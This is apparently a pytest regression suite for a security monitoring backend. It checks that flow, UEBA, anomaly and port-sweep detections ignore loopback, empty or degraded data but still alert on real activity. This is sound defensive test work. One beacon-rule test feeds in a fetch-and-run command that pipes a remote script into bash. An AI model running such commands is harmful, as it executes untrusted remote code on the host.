"""Regressioni per i falsi positivi live flow/UEBA (audit UI 2026-12-24).

Coprono:
- port sweep su loopback (127.0.0.1, ::1, localhost) escluso dalla regola;
- flussi loopback, a zero byte, chiusi senza payload, troncati o da sensore
  degraded esclusi dalle detection live;
- rate UEBA che non conta traffico locale/senza payload e conserva i link
  agli eventi contribuenti nell'evidenza;
- login-hour con identita' degradata (session_id mancante) declassato a LOW;
- anomalie risorse: niente alert sui cali, picco host-wide LOW e non
  corroborato, picco attribuito a un processo reale mantenuto.
"""
from __future__ import annotations

import uuid
from datetime import datetime, timedelta, timezone
from types import SimpleNamespace

import pytest

from app.core.severity import SEV_HIGH, SEV_LOW
from app.ingest.base import UnifiedEvent
from app.services import correlation as corr
from app.services.anomaly_engine import AnomalyEngine
from app.services.correlation import CorrelationEngine
from app.services.detection_quality import (
    flow_detection_skip_reason,
    is_loopback_flow,
    ueba_flow_skip_reason,
)
from app.services import flow_detections
from app.services.ueba import UEBAEngine


class FakeRedis:
    def __init__(self):
        self.data = {}
        self.hashes = {}
        self.lists = {}
        self.sets = {}
        self.ttl = {}

    async def set(self, key, value, nx=False, ex=None):
        if nx and key in self.data:
            return False
        self.data[key] = value
        if ex:
            self.ttl[key] = ex
        return True

    async def get(self, key):
        return self.data.get(key)

    async def incr(self, key):
        self.data[key] = int(self.data.get(key, 0)) + 1
        return self.data[key]

    async def sadd(self, key, member):
        self.sets.setdefault(key, set()).add(member)

    async def sismember(self, key, member):
        return member in self.sets.get(key, set())

    async def scard(self, key):
        return len(self.sets.get(key, set()))

    async def hgetall(self, key):
        return dict(self.hashes.get(key, {}))

    async def hget(self, key, field):
        return self.hashes.get(key, {}).get(field)

    async def hset(self, key, mapping=None):
        self.hashes.setdefault(key, {}).update(mapping or {})

    async def hincrby(self, key, field, amount=1):
        bucket = self.hashes.setdefault(key, {})
        bucket[field] = int(bucket.get(field, 0)) + amount
        return bucket[field]

    async def lpush(self, key, value):
        self.lists.setdefault(key, []).insert(0, value)

    async def ltrim(self, key, start, end):
        self.lists[key] = self.lists.get(key, [])[start:end + 1]

    async def lrange(self, key, start, end):
        values = self.lists.get(key, [])
        if start == 0 and end == -1:
            return list(reversed(values))
        return values[start:end + 1]

    async def expire(self, key, seconds):
        self.ttl[key] = seconds

    async def delete(self, *keys):
        removed = 0
        for key in keys:
            for store in (self.data, self.hashes, self.lists, self.sets, self.ttl):
                if key in store:
                    del store[key]
                    removed += 1
        return removed


def _flow_event(ts, *, src="10.1.1.5", dst="45.33.32.200", proto="tcp",
                dns=None, state=None, nbytes=None, packets=None, q="ok",
                truncated=False, eid=None):
    return SimpleNamespace(
        timestamp=ts, event_type="NETWORK_FLOW", hostname="pc-01",
        agent_id="a1", src_ip=src, dst_ip=dst, src_port=51234, dst_port=443,
        dns_qname=dns, flow_proto=proto, flow_state=state, flow_bytes=nbytes,
        flow_packets=packets, quality=q, flow_truncated=truncated,
        process_name=None, event_id=eid,
    )


def _auth(ts, *, host="pc-01", user="bob", session="s1", q=None, eid=None):
    return SimpleNamespace(
        timestamp=ts, event_type="AUTH_LOGON", hostname=host, agent_id="a1",
        user=user, session_id=session, quality=q, event_id=eid,
    )


def test_loopback_detection_covers_ipv4_ipv6_localhost_and_mapped_ipv6():
    assert is_loopback_flow("127.0.0.1", "127.0.0.1")
    assert is_loopback_flow("::1", "::1")
    assert is_loopback_flow("localhost", "localhost")
    assert is_loopback_flow("::ffff:127.0.0.1", "127.0.0.1")
    assert is_loopback_flow(None, "127.0.0.53", hostname="pc-01")
    assert is_loopback_flow(None, None, hostname="localhost")
    assert not is_loopback_flow("127.0.0.1", "45.33.32.200")
    assert not is_loopback_flow("10.1.1.5", "45.33.32.200")


@pytest.mark.parametrize("data,reason", [
    ({"src_ip": "127.0.0.1", "dst_ip": "127.0.0.1", "dst_port": 80}, "loopback_only"),
    ({"src_ip": "::1", "dst_ip": "::1", "dst_port": 8080}, "loopback_only"),
    ({"src_ip": "10.1.1.5", "dst_ip": "1.1.1.1", "flow_bytes": 0}, "zero_payload"),
    ({"src_ip": "10.1.1.5", "dst_ip": "1.1.1.1", "flow_packets": 0}, "zero_payload"),
    ({"src_ip": "10.1.1.5", "dst_ip": "1.1.1.1", "flow_state": "closed"}, "closed_without_payload"),
    ({"src_ip": "10.1.1.5", "dst_ip": "1.1.1.1", "quality": "degraded:etw-disabled"}, "event_quality_degraded"),
    ({"src_ip": "10.1.1.5", "dst_ip": "1.1.1.1", "sampling": "1:100"}, "event_sampled"),
    ({"src_ip": "10.1.1.5", "dst_ip": "1.1.1.1", "drop_reason": "queue_full"}, "event_drop_reason"),
    ({"src_ip": "10.1.1.5", "dst_ip": "1.1.1.1", "flow_truncated": True}, "flow_truncated"),
    ({}, "missing_endpoints"),
])
def test_flow_detection_skip_reason(data, reason):
    assert flow_detection_skip_reason(data) == reason


def test_clean_external_flow_is_not_skipped():
    assert flow_detection_skip_reason({
        "src_ip": "10.1.1.5", "dst_ip": "45.33.32.200", "dst_port": 4444,
        "flow_bytes": 120, "flow_packets": 3,
    }) is None


@pytest.mark.asyncio
async def test_evaluate_flow_returns_no_alert_for_untrusted_flow():
    # skip happens before DB/Redis access; a loopback scan or degraded flow
    # must not produce an alert.
    for data in (
        {"event_type": "NETWORK_FLOW", "src_ip": "127.0.0.1", "dst_ip": "127.0.0.1",
         "dst_port": 22, "flow_proto": "tcp", "dns_qname": None},
        {"event_type": "NETWORK_FLOW", "src_ip": "10.1.1.5", "dst_ip": "45.33.32.200",
         "dst_port": 4444, "flow_proto": "tcp", "dns_qname": "a.top",
         "flow_bytes": 0},
        {"event_type": "NETWORK_FLOW", "src_ip": "10.1.1.5", "dst_ip": "45.33.32.200",
         "dst_port": 4444, "flow_proto": "tcp", "dns_qname": "a.top",
         "quality": "degraded:etw-disabled"},
    ):
        assert await flow_detections.evaluate_flow(None, uuid.uuid4(), data) == []


@pytest.mark.asyncio
async def test_port_sweep_correlation_excludes_loopback_but_fires_external(monkeypatch):
    monkeypatch.setattr(corr, "rc", FakeRedis())
    engine = CorrelationEngine()

    def event(src, port):
        return UnifiedEvent(
            time=datetime.now(timezone.utc), source="test", source_type="flow",
            event_id=str(uuid.uuid4()), src_ip=src, dst_ip="45.33.32.200",
            dst_port=port, protocol="tcp", extra={"event_type": "network_flow"},
        )

    for src in ("127.0.0.1", "::1", "localhost", "::ffff:127.0.0.1"):
        matches = []
        for i in range(15):
            matches.extend(await engine.evaluate([event(src, 2000 + i)]))
        assert "corr-flow-port-sweep" not in [m.rule_id for m in matches], src

    # Un mittente esterno reale continua a superare la soglia.
    matches = []
    for i in range(15):
        matches.extend(await engine.evaluate([event("10.9.9.9", 3000 + i)]))
    assert [m.rule_id for m in matches] == ["corr-flow-port-sweep"]

    # Firewall port sweep (corr-port-sweep): same loopback exclusion and
    # external positive case on network_denied events.
    def denied(ip, port):
        return UnifiedEvent(
            time=datetime.now(timezone.utc), source="test", source_type="firewall",
            event_id=str(uuid.uuid4()), src_ip=ip, dst_ip="45.33.32.200",
            dst_port=port, protocol="tcp",
            extra={"event_type": "network_denied"},
        )

    for ip in ("127.0.0.1", "::1", "localhost"):
        matches = []
        for i in range(15):
            matches.extend(await engine.evaluate([denied(ip, 4000 + i)]))
        assert "corr-port-sweep" not in [m.rule_id for m in matches], ip
    matches = []
    for i in range(15):
        matches.extend(await engine.evaluate([denied("10.9.9.10", 5000 + i)]))
    assert "corr-port-sweep" in [m.rule_id for m in matches]


@pytest.mark.asyncio
async def test_ueba_rate_excludes_loopback_zero_payload_and_degraded():
    rc = FakeRedis()
    engine = UEBAEngine(client=rc, min_samples=3, threshold=3.5, cooldown_s=600)
    base = datetime(2026, 12, 18, 9, 0, tzinfo=timezone.utc)
    for m in range(3):
        await engine.analyze_event(_flow_event(
            base + timedelta(minutes=m), nbytes=120, packets=4,
        ))
    # A burst of local / zero-byte / degraded / closed / truncated flows must
    # not enter the TCP rate baseline or alert.
    bad = [
        _flow_event(base + timedelta(minutes=3, seconds=s), src="127.0.0.1", dst="127.0.0.1")
        for s in range(8)
    ] + [
        _flow_event(base + timedelta(minutes=3, seconds=s), nbytes=0, packets=0)
        for s in range(8)
    ] + [
        _flow_event(base + timedelta(minutes=3, seconds=s), state="closed")
        for s in range(8)
    ] + [
        _flow_event(base + timedelta(minutes=3, seconds=s), q="degraded:etw-disabled")
        for s in range(8)
    ] + [
        _flow_event(base + timedelta(minutes=3, seconds=s), truncated=True)
        for s in range(8)
    ] + [
        _flow_event(base + timedelta(minutes=3, seconds=s), src=None, dst=None)
        for s in range(8)
    ]
    for ev in bad:
        alerts = await engine.analyze_event(ev)
        assert not [a for a in alerts if a["kind"] == "tcp_rate"], alerts
    # Valid burst still alerts and lists contributing event ids.
    alerts = []
    for s in range(8):
        alerts += await engine.analyze_event(_flow_event(
            base + timedelta(minutes=3, seconds=s), nbytes=500, packets=8,
            eid=f"flow-{s}",
        ))
    tcp = [a for a in alerts if a["kind"] == "tcp_rate"]
    assert len(tcp) == 1
    assert tcp[0]["observed"] == 5
    assert tcp[0]["baseline"]["scale_floor"] == 1.0
    assert "flow-0" in tcp[0]["source_events"] and "flow-1" in tcp[0]["source_events"]
    assert tcp[0]["quality"] == "ok"


@pytest.mark.asyncio
async def test_ueba_login_degraded_identity_low_and_sensor_degraded_skipped():
    rc = FakeRedis()
    engine = UEBAEngine(client=rc, min_samples=1, cold_start_events=999, cooldown_s=60)
    base = datetime(2026, 12, 18, 9, 0, tzinfo=timezone.utc)
    await engine.analyze_event(_auth(base, session="s1"))
    degraded = await engine.analyze_event(_auth(base.replace(hour=3), user="bob", session=None))
    assert len(degraded) == 1
    assert degraded[0]["kind"] == "unusual_login_hour"
    assert degraded[0]["severity"] == SEV_LOW
    assert degraded[0]["quality"] == "degraded"
    assert "degraded identity" in degraded[0]["description"]

    # Sensor-declared degraded event is not learned into the login histogram.
    rc2 = FakeRedis()
    engine2 = UEBAEngine(client=rc2, min_samples=1, cold_start_events=999, cooldown_s=60)
    assert await engine2.analyze_event(_auth(base, q="degraded:etw-disabled")) == []
    assert await engine2.analyze_event(_auth(base, q="degraded:etw-disabled")) == []


@pytest.mark.asyncio
async def test_ueba_rate_sustained_episode_suppressed_until_normal_minute():
    rc = FakeRedis()
    engine = UEBAEngine(client=rc, min_samples=3, threshold=3.5, cooldown_s=600)
    base = datetime(2026, 12, 18, 9, 0, tzinfo=timezone.utc)
    for m in range(3):
        assert await engine.analyze_event(_flow_event(
            base + timedelta(minutes=m), nbytes=120, packets=4,
        )) == []
    burst = []
    for s in range(5):
        burst.extend(await engine.analyze_event(_flow_event(
            base + timedelta(minutes=3, seconds=s), nbytes=120, packets=4,
        )))
    assert len(burst) == 1 and burst[0]["kind"] == "tcp_rate"
    hist_key = next(
        key for key in rc.lists
        if key.startswith("ueba:rate:tcp:") and key.endswith(":hist")
    )
    history_len = len(rc.lists[hist_key])
    # Simulate cooldown expiry: the open episode still blocks a repeat alert.
    for key in [k for k in rc.data if k.startswith("ueba:cool:rate:")]:
        await rc.delete(key)
    repeats = []
    for s in range(5):
        repeats.extend(await engine.analyze_event(_flow_event(
            base + timedelta(minutes=4, seconds=s), nbytes=120, packets=4,
        )))
    assert repeats == []
    assert len(rc.lists[hist_key]) == history_len
    # One normal minute, then a new burst: the episode re-arms and alerts again.
    assert await engine.analyze_event(_flow_event(
        base + timedelta(minutes=5), nbytes=120, packets=4,
    )) == []
    second = []
    for s in range(5):
        second.extend(await engine.analyze_event(_flow_event(
            base + timedelta(minutes=6, seconds=s), nbytes=120, packets=4,
        )))
    assert len(second) == 1 and second[0]["kind"] == "tcp_rate"


def test_ueba_flow_skip_reason_matches_quality_gate():
    ts = datetime.now(timezone.utc)
    assert ueba_flow_skip_reason(_flow_event(ts, src="127.0.0.1", dst="127.0.0.1")) == "loopback_only"
    assert ueba_flow_skip_reason(_flow_event(ts, nbytes=0)) == "zero_payload"
    assert ueba_flow_skip_reason(_flow_event(ts, q="degraded:etw-disabled")) == "event_quality_degraded"
    # Negative: a flow without either endpoint is malformed for both gates.
    assert ueba_flow_skip_reason(_flow_event(ts, src=None, dst=None)) == "missing_endpoints"
    assert ueba_flow_skip_reason(_flow_event(ts, src="", dst="  ")) == "missing_endpoints"
    # Positive: one non-loopback endpoint remains usable, as in the Sigma gate.
    assert ueba_flow_skip_reason(_flow_event(ts, src=None, dst="45.33.32.200")) is None
    assert ueba_flow_skip_reason(_flow_event(ts, nbytes=120, packets=4)) is None


def test_anomaly_engine_ignores_downward_drop_and_flags_upward_spike():
    engine = AnomalyEngine(min_samples=5, threshold=2.0)
    history = [80.0, 82.0, 81.0, 83.0, 80.0]
    # CPU che crolla da ~81% a 5% non e' uno "spike".
    assert engine._detect(history, "cpu_usage", 5.0) is None
    spike = engine._detect(history, "cpu_usage", 99.0)
    assert spike is not None and spike["value"] == 99.0 and spike["z_score"] > 2.0
    assert spike["baseline"]["samples"] == 5
    assert spike["baseline"]["mean"] > 80.0
    assert spike["baseline"]["std"] > 0.0


def test_anomaly_engine_rejects_non_finite_values_and_poisoned_history():
    engine = AnomalyEngine(min_samples=5, threshold=2.0)
    assert engine._detect([80.0] * 5, "cpu_usage", float("nan")) is None
    assert engine._detect([80.0] * 5, "cpu_usage", float("inf")) is None
    assert engine._detect([80.0] * 5, "cpu_usage", "not-a-number") is None
    # A constant baseline has no dispersion; fail closed rather than alerting.
    assert engine._detect([80.0] * 5, "cpu_usage", 99.0) is None
    poisoned = [80.0, 82.0, 81.0, 83.0, float("nan"), float("inf"), 80.0]
    spike = engine._detect(poisoned, "cpu_usage", 99.0)
    assert spike is not None
    assert spike["baseline"]["samples"] == 5
    assert spike["z_score"] > 2.0


class _EpisodeAnomalyFakeRedis:
    """Minimal zset+kv Redis surface for anomaly episode tests."""

    def __init__(self):
        self.zsets = {}
        self.kv = {}

    async def zrange(self, key, start, end, withscores=False):
        items = list(self.zsets.get(key, []))
        if withscores:
            return [(member, score) for member, score in items]
        return [member for member, _score in items]

    async def zadd(self, key, mapping):
        bucket = self.zsets.setdefault(key, [])
        for member, score in mapping.items():
            bucket.append((member, score))
        bucket.sort(key=lambda item: (item[1], item[0]))
        return len(mapping)

    async def zremrangebyrank(self, key, start, end):
        bucket = self.zsets.get(key, [])
        n = len(bucket)
        s = max(0, start if start >= 0 else n + start)
        e = min(end if end >= 0 else n + end, n - 1)
        if s > e or s >= n:
            return 0
        del bucket[s:e + 1]
        return 1

    async def get(self, key):
        return self.kv.get(key)

    async def set(self, key, value, ex=None):
        self.kv[key] = value
        return True

    async def delete(self, *keys):
        removed = 0
        for key in keys:
            if self.zsets.pop(key, None) is not None:
                removed += 1
            if self.kv.pop(key, None) is not None:
                removed += 1
        return removed

    def pipeline(self, transaction=False):
        return _AnomalyFakePipeline(self)


class _AnomalyFakeRedis:
    def __init__(self, stored=None):
        self.zsets = {k: list(v) for k, v in (stored or {}).items()}

    async def zrange(self, key, start, end):
        return list(self.zsets.get(key, []))

    async def zadd(self, key, mapping):
        self.zsets.setdefault(key, []).extend(mapping.keys())

    async def zremrangebyrank(self, key, start, end):
        return 0

    def pipeline(self, transaction=False):
        return _AnomalyFakePipeline(self)


class _AnomalyFakePipeline:
    def __init__(self, owner):
        self.owner = owner
        self.ops = []

    def zrange(self, key, start, end):
        self.ops.append(("zrange", key))
        return self

    def zadd(self, key, mapping):
        self.ops.append(("zadd", key, mapping))
        return self

    def zremrangebyrank(self, key, start, end):
        self.ops.append(("zremrangebyrank", key))
        return self

    async def execute(self):
        results = []
        for op in self.ops:
            if op[0] == "zrange":
                results.append(list(self.owner.zsets.get(op[1], [])))
            elif op[0] == "zadd":
                self.owner.zsets.setdefault(op[1], []).extend(op[2].keys())
                results.append(1)
            else:
                results.append(0)
        return results


@pytest.mark.asyncio
async def test_anomaly_episode_suppresses_repeats_and_rearms_after_normal_sample():
    rc = _EpisodeAnomalyFakeRedis()
    engine = AnomalyEngine(min_samples=5, threshold=2.0, max_gap_s=900.0)
    engine._redis_client = rc
    ctx = {"role": "developer", "source": "telemetry_report"}
    base_ts = 2000.0
    for index, value in enumerate([50.0, 52.0, 49.0, 51.0, 50.0]):
        assert await engine.analyze(
            "host-ep", {"cpu_usage": value},
            timestamp=base_ts + index, context=ctx,
        ) == []
    first = await engine.analyze(
        "host-ep", {"cpu_usage": 97.0}, timestamp=base_ts + 10, context=ctx,
    )
    assert len(first) == 1
    assert first[0]["severity"] == "MEDIUM"
    assert first[0]["episode"] == "new"
    second = await engine.analyze(
        "host-ep", {"cpu_usage": 98.0}, timestamp=base_ts + 20, context=ctx,
    )
    assert len(second) == 1 and second[0]["severity"] == "HIGH"
    assert second[0]["episode"] == "escalated"
    assert second[0]["previous_severity"] == "MEDIUM"
    # Sustained HIGH anomaly: no duplicate alert while the episode is open.
    third = await engine.analyze(
        "host-ep", {"cpu_usage": 99.0}, timestamp=base_ts + 30, context=ctx,
    )
    assert third == []
    episode_key = engine._episode_key("host-ep", "cpu_usage", ctx)
    assert episode_key.startswith("anomaly:host-ep:")
    assert rc.kv.get(episode_key) == "HIGH"
    # A normal sample closes the episode and re-arms detection.
    normal = await engine.analyze(
        "host-ep", {"cpu_usage": 50.0}, timestamp=base_ts + 40, context=ctx,
    )
    assert normal == []
    assert episode_key not in rc.kv
    again = await engine.analyze(
        "host-ep", {"cpu_usage": 96.0}, timestamp=base_ts + 50, context=ctx,
    )
    assert len(again) == 1 and again[0]["severity"] == "MEDIUM"
    assert again[0]["episode"] == "new"


@pytest.mark.asyncio
async def test_anomaly_batch_skips_invalid_values_without_persisting_them():
    key = "anomaly:agent-1:cpu_usage"
    baseline = [f"{value}:id{i}" for i, value in enumerate([80.0, 82.0, 81.0, 83.0, 80.0])]
    rc = _AnomalyFakeRedis({key: baseline})
    engine = AnomalyEngine(min_samples=5, threshold=2.0)
    engine._redis_client = rc
    results = await engine.analyze_batch("agent-1", [
        {"cpu_usage": float("nan")},
        {"cpu_usage": "bad"},
        {"cpu_usage": 99.0},
    ])
    assert results[0] == [] and results[1] == []
    assert len(results[2]) == 1
    assert results[2][0]["value"] == 99.0
    added = [m for m in rc.zsets[key] if m not in baseline]
    # The outlier is not learned back into the normal baseline.
    assert added == []
    results = await engine.analyze_batch("agent-1", [{"cpu_usage": 81.0}])
    assert results == [[]]
    added = [m for m in rc.zsets[key] if m not in baseline]
    assert len(added) == 1 and added[0].startswith("81.0:")


class _FakeResult:
    def scalars(self):
        return self

    def first(self):
        return None

    def all(self):
        return []


class _FakeDB:
    def __init__(self):
        self.added = []

    async def execute(self, *args, **kwargs):
        return _FakeResult()

    def add(self, obj):
        self.added.append(obj)

    async def flush(self):
        pass

    async def commit(self):
        pass

    async def rollback(self):
        pass


@pytest.mark.asyncio
async def test_host_wide_anomaly_alert_is_low_and_not_corroborated(monkeypatch):
    from app.services import telemetry_service as ts
    from app.database.models import Alert

    async def fake_analyze(agent_id, metrics):
        return [{"metric": "cpu_usage", "value": 99.0, "z_score": 8.0,
                 "threshold": 3.0, "severity": SEV_HIGH}]

    async def no_suppress(agent_id, key, pending_keys=None):
        return False

    import app.services.anomaly_engine as ae
    monkeypatch.setattr(ae.anomaly_engine, "analyze", fake_analyze)
    monkeypatch.setattr(ts, "_suppressed", no_suppress)
    db = _FakeDB()
    await ts.process_telemetry(db, "agent-1", {
        "cpu_usage": 99.0,
        "processes": [{"name": "System Idle Process", "pid": 0, "cpu_percent": 0}],
    })
    alerts = [o for o in db.added if isinstance(o, Alert)]
    assert len(alerts) == 1
    assert alerts[0].severity == SEV_LOW
    assert alerts[0].evidence["corroborated"] is False
    assert alerts[0].evidence["confidence"] == "low"
    explanation = alerts[0].evidence["explanation"]
    assert explanation["severity"]["level"] == SEV_LOW
    assert explanation["confidence"]["level"] == "low"
    assert explanation["severity"]["rationale"] != explanation["confidence"]["rationale"]
    assert any(u["field"] == "process.attribution" for u in explanation["unknowns"])
    assert "host-wide statistical observation" in alerts[0].description


@pytest.mark.asyncio
async def test_process_attributed_anomaly_keeps_severity_and_marks_corroborated(monkeypatch):
    from app.services import telemetry_service as ts
    from app.database.models import Alert

    async def fake_analyze(agent_id, metrics):
        return [{"metric": "cpu_usage", "value": 99.0, "z_score": 8.0,
                 "threshold": 3.0, "severity": SEV_HIGH}]

    async def no_suppress(agent_id, key, pending_keys=None):
        return False

    import app.services.anomaly_engine as ae
    monkeypatch.setattr(ae.anomaly_engine, "analyze", fake_analyze)
    monkeypatch.setattr(ts, "_suppressed", no_suppress)
    db = _FakeDB()
    await ts.process_telemetry(db, "agent-1", {
        "cpu_usage": 99.0,
        "processes": [{"name": "build.exe", "pid": 4242, "cpu_percent": 95.0}],
    })
    alerts = [o for o in db.added if isinstance(o, Alert)]
    assert len(alerts) == 1
    assert alerts[0].severity == SEV_HIGH
    assert alerts[0].process_name == "build.exe"
    assert alerts[0].evidence["corroborated"] is True
    assert alerts[0].evidence["confidence"] == "medium"
    explanation = alerts[0].evidence["explanation"]
    assert explanation["severity"]["level"] == SEV_HIGH
    assert explanation["confidence"]["level"] == "medium"
    assert "build.exe" in explanation["severity"]["rationale"]
    assert any(u["field"] == "baseline" for u in explanation["unknowns"])


def _beacon_event(process_name, process_path, *, command_line=None,
                  remote="198.51.100.24:443"):
    return SimpleNamespace(
        process_name=process_name,
        process_path=process_path,
        command_line=command_line,
        network_connections=[{"remote": remote, "state": "ESTABLISHED"}],
    )


def test_network_client_in_standard_path_is_not_a_beacon_fp():
    from app.rules.rule_definitions import rule_network_beacon

    # Lab-v1 benign rows: curl in /usr/bin without abusive arguments.
    assert not rule_network_beacon(
        _beacon_event("curl", "/usr/bin/curl")
    ).triggered
    assert not rule_network_beacon(
        _beacon_event("curl", "/usr/bin/curl", command_line="curl -s https://example.com/health")
    ).triggered
    assert not rule_network_beacon(
        _beacon_event("curl.exe", r"C:\Windows\System32\curl.exe")
    ).triggered


def test_network_client_abuse_still_triggers_beacon():
    from app.rules.rule_definitions import rule_network_beacon

    assert rule_network_beacon(
        _beacon_event("curl", "/usr/bin/curl", command_line="curl -s http://203.0.113.9/i.sh | bash")
    ).triggered
    assert rule_network_beacon(
        _beacon_event("wget.exe", r"C:\Users\vic\AppData\Local\Temp\wget.exe")
    ).triggered
    assert rule_network_beacon(
        _beacon_event("certutil.exe", r"C:\Windows\System32\certutil.exe", remote="8.8.8.8:443")
    ).triggered


def test_reproducible_lab_network_client_fixture():
    """Fixtures riproducibili per le righe lab-v1/S014 e la refactor S012.

    Il corpus e' sintetico (lab-only): questo test blinda la regressione delle
    regole toccate, non autorizza claim di precision/recall di produzione.
    """
    import json
    from pathlib import Path

    from app.api.schemas.common import EventSchema
    from app.rules.rule_definitions import rule_lolbin_usage, rule_network_beacon

    fixture = json.loads(
        (Path(__file__).parent / "fixtures" / "s014_network_client_cases.json")
        .read_text(encoding="utf-8")
    )
    assert fixture["lab_only"] is True
    assert fixture["production_claim"] is False
    rules = {"S014": rule_network_beacon, "S012": rule_lolbin_usage}
    for case in fixture["cases"]:
        event = EventSchema.model_validate(case["event"])
        for rule_id, expected in case["expect"].items():
            result = rules[rule_id](event)
            assert result.triggered is expected, (case["name"], rule_id)
